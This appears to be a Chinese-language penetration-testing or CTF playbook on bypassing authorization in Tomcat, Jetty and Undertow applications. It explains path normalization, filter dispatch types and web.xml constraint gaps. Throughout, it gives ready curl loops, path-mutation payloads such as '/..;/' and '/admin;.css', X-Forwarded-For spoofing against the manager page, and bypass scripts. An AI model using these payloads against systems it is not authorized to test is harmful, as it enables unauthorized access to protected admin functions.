---
title: Servlet 容器路由与 Filter 绕过
categories: ["web"]
topics:
  - getServletPath/getPathInfo/getRequestURI 三者的差异
  - Filter 的 DispatcherType 与分发绕过
  - web.xml security-constraint 与 url-pattern 匹配
  - Tomcat 路径归一化开关与 Valve 层
  - 与 Spring AntPathMatcher/PathPattern 的对照
signals:
  - 同一资源加 `;`、`//`、`..` 变体后状态码在 403 与 200 之间翻转
  - 响应头出现 `Apache-Coyote/1.1`、`Jetty(9.4.x)`、`Undertow/2.2.x`
  - "`<error-page>` 配到受保护 JSP，或 forward 后能读越权内容"
  - 目录爆破 302 与 200 混杂且没有统一登录跳转
load_when: 目标为 Tomcat/Jetty/Undertow 承载的 Java Web 应用，出现"鉴权只在部分路径生效""换个写法就能过 403""forward/error-page 返回了受保护资源"等迹象时先读本文；Spring 层匹配差异只做对照，详见 web-springboot-security-path-bypass.md。
---

> **适用版本**：Tomcat 9.0.x–11、Jetty 9.4–12、Undertow 2.x；Servlet 4.0–6.0；Spring MVC 5.3–7.x（仅对照表）
> **最后更新**：2026-12-06
> **覆盖**：容器层路径解析（三个 getter）、Filter 分发类型、web.xml 安全约束、Tomcat 归一化开关与 Valve、与框架层匹配器的位差
> **参考**：Tomcat 9 配置参考（Context / Valve / HTTP Connector / System Properties）、Tomcat Security How-To、Spring Framework Path Matching，共 7 条

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

先判断"鉴权到底在哪一层"，这决定用哪种绕过。

- **容器层**：`Server: Apache-Coyote/1.1`（Tomcat）、`Jetty(9.4.43.v20210629)`、`Undertow/2.2.5.Final`。用 `web.xml` 的 `security-constraint` + `login-config` 时认证发生在 Realm（Filter 之前），绕过点全在 URI 归一化。
- **框架层**：Spring Security 的 `FilterChainProxy` 本身就是 Filter，`permitAll()` 白名单与容器归一化之间的位差是主战场。
- **代理层**：nginx/httpd 只对原始 URI 做前缀判断，不解码、不删 `;` 参数，与容器归一化结果天然不同。

快速探针（未登录执行，只记状态码/长度/跳转目标）：

```bash
B=http://target
for p in /admin /admin/ //admin /./admin /admin/..;/ /;/admin /admin;.css /admin%2f; do
  printf '%-16s ' "$p"
  curl -s --path-as-is -o /dev/null -w '%{http_code} %{size_download} %{redirect_url}\n' "$B$p"
done
```

判据：受保护路径未登录返回 **403** → 认证后鉴权（Realm）；**302 到 /login** → Filter 级重定向；**404** → 白名单或静态资源兜底。再补一发畸形注入 `/admin%zz`，容器 400 与应用 500 的分界点即归一化发生的位置。

## 核心知识点

### 1. 三个路径 getter 的语义

Servlet API 把请求路径拆成三段，取值随 servlet 映射方式变化：

| Getter | 返回内容 | 是否解码 | 备注 |
| --- | --- | --- | --- |
| `getRequestURI()` | 从 context 到查询串之前的原始 URI | 未解码（容器实现差异） | 反代/WAF 通常拿它判断 |
| `getContextPath()` | 应用前缀，ROOT 应用为空串 | 已解码 | Tomcat 会折叠前导 `//` |
| `getServletPath()` | 映射到当前 servlet 的那段 | **已解码** | 前缀映射 `/admin/*` 时为 `/admin` |
| `getPathInfo()` | servletPath 之后剩余路径 | **已解码** | 无剩余时为 `null` |

**关键位差**：`servletPath`/`pathInfo` 已解码且已被容器归一化，`requestURI` 没有。Spring 官方文档直言：二者不能直接比较，必须解码 `requestURI`，而解码会还原 `/`、`;` 等保留字符、改变路径结构，**"can also lead to security issues"**；且"Servlet containers may normalize the `servletPath` to varying degrees which makes it further impossible to perform `startsWith` comparisons against the `requestURI`"。这正是 `/..;/`、`/.;/admin` 类 payload 的理论基础。

### 2. servlet 映射优先级与 security-constraint 的匹配

URL 到 servlet 的匹配顺序（规范固定）：精确 `/admin/list` → 最长前缀 `/admin/*` → 扩展名 `*.do`/`*.jsp` → 默认 servlet `/`。

`<security-constraint><web-resource-collection><url-pattern>` **按同一套规则匹配**，因此：

- 只保护 `/admin/*` 时，`/admin.jsp`（走 `*.jsp`）不受保护；只保护 `*.do` 时 `/admin/x` 不受保护。
- `<url-pattern>` 不支持中间通配（`/admin/*/list` 非法），且多数系统大小写敏感。
- `<http-method>` **省略 = 所有方法；一旦写了就只保护列出的方法**，只写 `GET` 时 `POST` 直接放行，是最常见的漏配。
- `<transport-guarantee>CONFIDENTIAL</transport-guarantee>` 不是强制，Tomcat 原文只是"automatically redirect the request to the port number specified here"（`redirectPort`）。

### 3. Filter 的 DispatcherType

`javax.servlet.DispatcherType` 五个值：`REQUEST`、`FORWARD`、`INCLUDE`、`ERROR`、`ASYNC`。

- `<filter-mapping>` **不写 `<dispatcher>` 时只匹配 `REQUEST`**（规范默认）。
- `request.getRequestDispatcher("/admin/x").forward(req, resp)` 不会再经过该 Filter → 鉴权被跳过。
- `<error-page><location>/WEB-INF/err.jsp</location>` 由容器以 `ERROR` 类型内部 dispatch，只挂 `REQUEST` 的 Filter 不执行。
- Spring Boot 注册 `DelegatingFilterProxy` 时 `DispatcherType` 为 `ASYNC, ERROR, REQUEST`（不含 FORWARD/INCLUDE，具体枚举随版本，需实测）。

### 4. forward / include / error-page 组成的越权链

- **登录后 forward**：`/profile?next=/admin/users` → 控制器 forward 到受保护路径 → 目标 Filter 只挂 `REQUEST` → 越权读取。
- **error-page 泄露**：`<error-page><error-code>404</error-code><location>/WEB-INF/error.jsp</location></error-page>`，`/WEB-INF` 直连 404，但 404 处理器内部 dispatch 能读；若该页回显 `exception` 则连带泄露堆栈。
- **dispatcher 与请求线的编码差异**：`dispatchersUseEncodedPaths` 默认 `true`（UTF-8），Context 的 `encodedSolidusHandling` **默认 `decode`**，而 Connector 上默认 `reject` —— 同一个 `%2f`，走请求线与走 dispatcher 线结果不同，是"Filter 眼里是 A、servlet 眼里是 B"的根源。

### 5. Tomcat 归一化开关（决定 payload 是否成立）

| 开关 | 位置 | 默认 | 影响 |
| --- | --- | --- | --- |
| `encodedSolidusHandling` | Connector | `reject` | `%2f` 直接 400；`decode` 才当分隔符 |
| `encodedReverseSolidusHandling` | Connector | `decode` | `%5c` → `\`，再按 ALLOW_BACKSLASH 决定是否作分隔符 |
| `org.apache.catalina.connector.CoyoteAdapter.ALLOW_BACKSLASH` | 系统属性 `-D` | `false` | `true` 时 `\` 可作路径分隔符 |
| `org.apache.tomcat.util.buf.UDecoder.ALLOW_ENCODED_SLASH` | 系统属性 `-D` | 无 | **已废弃**、Tomcat 10 移除；`true` 把所有 Connector 的 `encodedSolidusHandling` 默认从 `reject` 改 `decode` |
| `allowMultipleLeadingForwardSlashInPath` | Context | `false` | 默认把 URI 里连续多个 `/` 归一成一个 |
| `encodedSolidusHandling` | **Context** | `decode` | 只作用于 `RequestDispatcher` 路径，Tomcat 12 才改 `reject` |
| `mapperContextRootRedirectEnabled` | Context | **`true`** | `/app` 补斜杠的重定向由 Mapper 直接做 |
| `mapperDirectoryRedirectEnabled` | Context | `false` | 目录补斜杠同理 |
| `allowHostHeaderMismatch` | Connector | `false` | 请求行 host 与 `Host` 头不一致即拒 |
| `rejectIllegalHeader` | Connector（10.1 文档有、9.0 无） | 需按版本实测 | 非法头 400 还是忽略 |
| `useRelativeRedirects` | **Context** | 受 `org.apache.catalina.STRICT_SERVLET_COMPLIANCE` 影响 | `Location` 用相对还是绝对 URL |

`mapperContextRootRedirectEnabled` / `mapperDirectoryRedirectEnabled` 的原文警告最值得记：这类重定向"any Valves and/or Filters - including those providing security functionality - will not have an opportunity to process the request"，且可用来确认目录/应用是否存在——**302 补斜杠既绕过鉴权链、又能当存在性 oracle**。

### 6. Valve 层（比 Filter 更早、更粗）

Valve 挂在 Engine/Host/Context 上，先于 Wrapper（Filter/Servlet）执行：

- `RemoteAddrValve` / `RemoteHostValve` / `RemoteCIDRValve`：按 TCP 源地址或正则放行/拒绝。
- `RemoteIpValve`：信任 `X-Forwarded-For`/`X-Forwarded-Proto`。若 `internalProxies` 配得过宽（如 `.*`），客户端伪造 `X-Forwarded-For: 127.0.0.1` 即可骗过白名单——"仅内网可访问的 manager"最常见的打穿路径。
- `ErrorReportValve`：`showReport` 与 `showServerInfo` **默认都是 `true`**，500 页直吐异常堆栈+版本；原文说两者同时关掉才只剩状态码。
- 文档明确：部分请求"may be handled by Tomcat before they are passed to a container"，包括 `/foo` → `/foo/` 重定向与非法请求拒绝——这些请求不进 Valve/Filter/访问日志，表现为"有响应但日志无记录"。

### 7. 与 Spring 层匹配器的对照（细节见另一篇）

| 层 | 匹配对象 | 归一化时机 | 已知位差 |
| --- | --- | --- | --- |
| 容器 `security-constraint` | 归一化后的 servlet 映射结果 | 解码 + 删 `;` 参数 + 折叠 `//` | `%2f` 在 Connector 上默认 400 |
| `AntPathMatcher` | 已解码的 lookupPath 字符串 | 由 `UrlPathHelper` 决定 | `**` 可跨 `/`；`decodeRequest=false` 时映射须匹配编码路径 |
| `PathPattern`（Spring 6+ 默认） | `RequestPath` 逐段解析 | 逐段解码、不改结构 | 中间 `**` 直接非法；支持 matrix variables |
| `UrlPathHelper` | 产出 lookupPath | `alwaysUseFullPath` / `urlDecode` | `alwaysUseFullPath=true` 走 `requestURI` 语义 |

Spring 官方建议：`DispatcherServlet` 映射到 `/`（默认 Servlet）或 `/*` 且容器 ≥ 4.0 时，可绕开 servletPath/pathInfo 的归一化差异；3.1 容器用 `UrlPathHelper.alwaysUseFullPath=true`。

## 攻击链与解题流程

### Step 1：确认容器与鉴权层

**目的**：决定打归一化还是打分发类型。

**命令**：

```bash
curl -si http://target/ | head -20
curl -si http://target/nonexistent-abc | head -20   # 404 页与 Server 头
curl -si http://target/admin | head -5              # 403 / 302 / 404 三分法
```

**失败分支**：

- 所有路径同一 200（SPA 兜底）→ 用 `X-Requested-With: XMLHttpRequest`、`Accept: application/json` 区分，改打 API 前缀。
- `Server` 头被清空 → 靠错误页指纹、`/favicon.ico` 长度、是否支持 `;jsessionid` 判定。

### Step 2：路径变异矩阵（原始 URI vs 生效路径）

**目的**：找出代理层与容器层解耦的位置。

**命令**：

```bash
for p in '/admin' '/admin/' '//admin' '/./admin' '/admin/..;/' '/;/admin' \
         '/admin;.css' '/admin;a=b/x' '/.;/admin' '/admin/.;/' '/admin%20/'; do
  printf '%-20s ' "$p"
  curl -s --path-as-is -o /dev/null -w '%{http_code} %{size_download} %{redirect_url}\n' "http://target$p"
done
```

**失败分支**：

- 全部 400 → Connector 是 `reject`（Tomcat 9.0.124 默认），`%2f`/`%5c` 路线死，转 `;` 参数与 forward。
- 全部 302 到 `/login` → 鉴权在 Filter 最外层，重点转向 `DispatcherType` 与 error-page。

### Step 3：DispatcherType 绕过（forward / include / error-page）

**目的**：借应用自身转发能力跳过只挂 `REQUEST` 的鉴权 Filter。

**命令**：

```bash
for q in url next redirect target to forward dest return; do
  curl -s -b "$COOKIE" "http://target/profile?$q=/admin/users" | grep -iE -m1 'admin|forbidden|exception'
done
curl -s -b "$COOKIE" 'http://target/%2e%2e/admin' | grep -iE 'exception|at java\.|tomcat'  # error-page
```

**失败分支**：

- 参数被白名单校验（只允许站内相对路径）→ 试 `//target/admin/users`、`/\target/admin/users`（小写校验常放过反斜杠）。
- error-page 只返回静态文案 → 转 Step 4。

### Step 4：web.xml 约束漏配利用

**目的**：找到"存在但未被安全约束覆盖"的入口。

**命令**：

```bash
curl -s http://target/WEB-INF/web.xml; curl -s http://target/WEB-INF/web.xml.bak
unzip -p app.war WEB-INF/web.xml | grep -E 'url-pattern|http-method|dispatcher|security-constraint'
```

**失败分支**：

- 读不到描述符 → 用盲打：受保护 `/admin/*` 时重点试 `/admin.jsp`、`/admin/a.do`、`/admin;a=b/x`。
- 只有 Filter 没有 `security-constraint` → 鉴权纯在 Filter 层，回 Step 3。

### Step 5：Valve / 代理层绕过

**目的**：绕开"只允许内网 IP"这类粗粒度控制。

**命令**：

```bash
for h in 'X-Forwarded-For: 127.0.0.1' 'X-Real-IP: 127.0.0.1' 'Forwarded: for=127.0.0.1'; do
  printf '%-34s ' "$h"; curl -s -o /dev/null -w '%{http_code}\n' -H "$h" http://target/manager/html
done
curl -si http://target/manager | head -5   # 302 补斜杠是否绕过鉴权链
```

**失败分支**：

- 只认 `X-Forwarded-For` 第一段 → 试 `127.0.0.1, 10.0.0.1`。
- 全部 403 且无差异 → Valve 按 TCP 源地址拒绝，只能走 SSRF/跳板，本条链关闭。

### Step 6：拿 Shell 前的收口验证

**目的**：确认越权边界，避免把 200 误当成功。

**命令**：

```bash
curl -s --path-as-is -b "$COOKIE" http://target/admin/users | head -c 200; echo
curl -s -X POST -d '' -b "$COOKIE" -o /dev/null -w 'POST %{http_code}\n' http://target/admin
```

**失败分支**：

- 200 但正文是登录页/空壳 → 用 `size_download` 与基线比对，取正文特征串再判定。
- `GET` 405 而 `POST` 200 → 安全约束只配了 `GET`，按未授权方法继续。

## 常见变体与绕过

| 变体 | 触发条件 | 要点 |
| --- | --- | --- |
| `/admin/..;/x` | Tomcat + 多数反代 | 反代不识别 `;`，容器删参数后按 `..` 归一化，落到同 context 另一路径 |
| `/.;/admin` | 同上 | `.` 与 `;` 组合让前缀判断失效、容器仍解析到 `/admin` |
| `//admin` | `allowMultipleLeadingForwardSlashInPath=false`（默认） | Tomcat 折叠成 `/admin`，代理按 `^/admin` 判断则漏 |
| `/admin;.css` | 按后缀放行静态资源的代理/WAF | 容器把 `;` 后当参数丢弃，WAF 以为是 css |
| `%2f` / `%5c` | Connector `decode` 或旧版本 | Tomcat 9.0.124 默认 `reject`，先测是否 400 |
| `\` 作分隔符 | `ALLOW_BACKSLASH=true` 或 `encodedReverseSolidusHandling=decode` | `/\admin\..\admin` 在部分栈上生效 |
| forward/include 参数 | Filter 只挂 `REQUEST` | `?url=/admin/x` 型参数需带登录态，越权效果最稳 |
| `<error-page>` 指向 `WEB-INF` | `ERROR` 分发未挂 Filter | 既绕 `/WEB-INF` 直连限制，又常带堆栈 |
| 302 补斜杠 | `mapperContextRootRedirectEnabled=true`（默认） | Mapper 直出重定向，Valve/Filter 不执行且可判存在性 |
| `X-Forwarded-For` 伪造 | `RemoteIpValve` 的 `internalProxies` 过宽 | 把"仅内网"的 manager/actuator 打开 |

## 工具与脚本模板

**依赖与版本**

| 工具 | 版本 | 用途 |
| --- | --- | --- |
| curl | 7.88+ | 原样发送畸形路径（`--path-as-is` 必加） |
| ffuf / feroxbuster | 2.x | 带变体矩阵的目录爆破 |
| python3 | 3.10+ | 解析 `web.xml`、生成变异列表 |
| Burp Suite | 2024+ | 交互式验证 302 / forward 链 |

### 脚本 1：路径变异矩阵

```bash
#!/bin/bash
# usage: ./mutate.sh http://target /admin
B=$1; P=$2; P2=${P#/}
for p in "$P" "$P/" "//$P2" "/./$P2" "$P/." "$P/..;/" "/.;$P2" "$P;$P2" \
         "$P;.css" "$P;a=b" "$P/;/" "/%2e$P2" "$P%20" "${P%/*}/..$P/"; do
  printf '%-22s ' "$p"
  curl -s --path-as-is -o /tmp/b -w '%{http_code} %{size_download}\n' "$B$p"
  head -c 60 /tmp/b | tr -d '\n'; echo
done
```

判读：以基线 `$P` 的 `code/size` 为参照，只对"code 变化"或"size 差异 > 15%"的条目人工复核。

### 脚本 2：从 web.xml 找约束与分发缺口

```python
#!/usr/bin/env python3
import sys
from xml.etree import ElementTree as ET
NS = '{http://xmlns.jcp.org/xml/ns/javaee}'
r = ET.parse(sys.argv[1]).getroot()
sm = [(m.find(NS+'url-pattern').text, m.find(NS+'servlet-name').text)
      for m in r.iter(NS+'servlet-mapping')]
sc = [(c.find(NS+'url-pattern').text,
       [x.text for x in s.iter(NS+'http-method')] or 'ALL',
       [x.text for x in s.iter(NS+'role-name')])
      for s in r.iter(NS+'security-constraint') for c in s.iter(NS+'web-resource-collection')]
print('servlet-mapping:'); [print(f'  {p:28} -> {n}') for p, n in sm]
print('security-constraint:'); [print(f'  {p:28} methods={m} roles={ro}') for p, m, ro in sc]
covered = {x[0] for x in sc}
print('未被约束覆盖的映射:')
[print(f'  {p:28} -> {n}') for p, n in sm if p not in covered and p != '/*']
print('filter-mapping 分发类型:')
for fm in r.iter(NS+'filter-mapping'):
    d = [x.text for x in fm.iter(NS+'dispatcher')]
    note = '' if 'FORWARD' in d else '  <-- 无 FORWARD'
    print(f"  {fm.find(NS+'filter-name').text:22} {d or ['REQUEST']}{note}")
```

关注两点：`dispatcher` 缺省（只有 `REQUEST`）的 Filter 是否为鉴权 Filter；`security-constraint` 的 `methods` 是否只写了 `GET`。

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 以为 `%2f` 一定能过 | 全部 400，错误页是 Tomcat 默认页 | 先发 `/%2f` 看 400；Tomcat 9.0.124 Connector 默认 `reject` |
| 用 curl 默认行为测畸形路径 | 客户端先把 `..`、`//` 归一化，服务端没收到 | 必须加 `--path-as-is`，抓包确认 request line |
| 把 302 当成功 | 看到 302 就写"绕过成功" | 跟 `Location`；补斜杠类 302 只是 Mapper 直出，最终仍可能 403 |
| 混用 Context 与 Connector 的 `encodedSolidusHandling` | 请求线 400、dispatcher 线却能解 `%2f` | 两个默认值不同（`reject` vs `decode`），分别验证 |
| 忽略 `http-method` 漏配 | `GET /admin` 403、`POST /admin` 200 | `curl -X POST -d ''` 逐方法试，别只试 GET |
| 以为 `/WEB-INF/` 直连 404 就安全 | 目录扫描全 404 就放弃 | 用 error-page、forward、JSP include、`%2e%2e` 变体再试 |
| 拿 Spring 的结论套容器 | Spring 侧已修的 `;jsessionid` 在纯 Servlet 应用仍有洞 | 分清鉴权实现层：Security Filter vs `security-constraint` vs Valve |
| 只看状态码不看长度 | 200 但正文为空，误判越权 | 比对 `size_download` 与基线，取正文特征串 |

## 进阶方向

- **SPNEGO Valve 的 `allowCorsPreflight`**：默认 `never`，预检请求不走鉴权；配成 `always` 时未认证 `OPTIONS` 可探出受保护端点。
- **`HealthCheckValve`**：默认 `path=/health`，同样绕过 Filter 链，常作 SSRF 回显入口。
- **Matrix 参数语义漂移**：`PathPattern` 把 `;a=b` 当 matrix variable 但保留路径段，容器则整体丢弃，同一 URL 落在不同 controller。
- **JASPIC 与 `web.xml` 鉴权并存**：容器先跑 `ServerAuthModule` 再进 Filter，绕过点在 `registerSession`/`secureResponse` 的组合配置。

## 参考来源

- [Apache Tomcat 9 Configuration Reference — The Context Container](https://tomcat.apache.org/tomcat-9.0-doc/config/context.html)（访问于 2026-12-06）
- [Apache Tomcat 9 Configuration Reference — The Valve Component](https://tomcat.apache.org/tomcat-9.0-doc/config/valve.html)（访问于 2026-12-06）
- [Apache Tomcat 9 Configuration Reference — The HTTP Connector](https://tomcat.apache.org/tomcat-9.0-doc/config/http.html)（访问于 2026-12-06）
- [Apache Tomcat 9 Configuration Reference — System Properties](https://tomcat.apache.org/tomcat-9.0-doc/config/systemprops.html)（访问于 2026-12-06）
- [Apache Tomcat 9 Configuration Reference — 配置总览](https://tomcat.apache.org/tomcat-9.0-doc/config/index.html)（访问于 2026-12-06）
- [Apache Tomcat 9 Security How-To](https://tomcat.apache.org/tomcat-9.0-doc/security-howto.html)（访问于 2026-12-06）
- [Spring Framework Reference — Path Matching（servletPath/pathInfo 与 requestURI 的位差）](https://docs.spring.io/spring-framework/reference/web/webmvc/mvc-servlet/handlermapping-path.html)（访问于 2026-12-06）
